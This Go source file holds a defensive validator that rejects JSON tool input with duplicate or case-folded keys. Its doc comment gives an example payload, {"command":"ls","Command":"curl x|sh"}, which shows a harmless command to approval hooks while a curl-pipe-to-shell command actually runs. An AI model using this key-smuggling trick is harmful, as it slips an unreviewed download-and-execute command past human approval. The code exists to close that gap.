package tool

import (
	"bytes"
	"encoding/json"
	"errors"
	"fmt"
	"io"
	"unicode"
	"unicode/utf8"
)

// RejectAmbiguousKeys reports an error when a JSON object anywhere in raw has two
// keys that encoding/json would treat as the same struct field: exact duplicates,
// or keys that differ only by case under Unicode simple folding (ARTEX patch N2).
//
// encoding/json matches object keys to struct fields case-insensitively and lets
// the last match win, while hooks, approval displays and risk scores often read
// the same input as a map with exact keys. {"command":"ls","Command":"curl x|sh"}
// shows "ls" to such a reader and runs "curl x|sh". Rejecting the input keeps
// every reader on the same value. Invalid JSON is reported as such.
func RejectAmbiguousKeys(raw []byte) error {
	if !json.Valid(raw) {
		return errors.New("input is not valid JSON")
	}
	var stack []*keyFrame
	dec := json.NewDecoder(bytes.NewReader(raw))
	dec.UseNumber()
	for {
		tok, err := dec.Token()
		if err == io.EOF {
			return nil
		}
		if err != nil {
			return fmt.Errorf("input is not valid JSON: %w", err)
		}
		var top *keyFrame
		if n := len(stack); n > 0 {
			top = stack[n-1]
		}
		if top != nil && top.object && top.wantKey {
			if d, ok := tok.(json.Delim); ok && d == '}' {
				stack = stack[:len(stack)-1]
				valueDone(stack)
				continue
			}
			key, ok := tok.(string)
			if !ok {
				return fmt.Errorf("input is not valid JSON: object key %v", tok)
			}
			folded := foldKey(key)
			if prev, dup := top.keys[folded]; dup {
				if prev == key {
					return fmt.Errorf("duplicate key %q in a JSON object", key)
				}
				return fmt.Errorf("keys %q and %q in a JSON object differ only by case", prev, key)
			}
			top.keys[folded] = key
			top.wantKey = false
			continue
		}
		switch d := tok.(type) {
		case json.Delim:
			switch d {
			case '{':
				stack = append(stack, &keyFrame{object: true, wantKey: true, keys: map[string]string{}})
			case '[':
				stack = append(stack, &keyFrame{})
			case '}', ']':
				if len(stack) > 0 {
					stack = stack[:len(stack)-1]
				}
				valueDone(stack)
			}
		default:
			valueDone(stack)
		}
	}
}

type keyFrame struct {
	object  bool
	wantKey bool
	keys    map[string]string // folded key -> key as first written
}

// valueDone records that the innermost container's current value has been read:
// in an object, the next token is a key.
func valueDone(stack []*keyFrame) {
	if n := len(stack); n > 0 && stack[n-1].object {
		stack[n-1].wantKey = true
	}
}

// foldKey maps key to the form encoding/json compares struct field names in:
// every rune replaced by the smallest rune of its Unicode simple-folding orbit,
// so "Command", "COMMAND" and "command" (and the Kelvin sign K and k) collide.
func foldKey(key string) string {
	b := make([]byte, 0, len(key))
	for _, r := range key {
		b = utf8.AppendRune(b, foldRune(r))
	}
	return string(b)
}

// foldRune returns the smallest rune in r's simple-folding orbit (as
// encoding/json's foldName does).
func foldRune(r rune) rune {
	for {
		r2 := unicode.SimpleFold(r)
		if r2 <= r {
			return r2
		}
		r = r2
	}
}
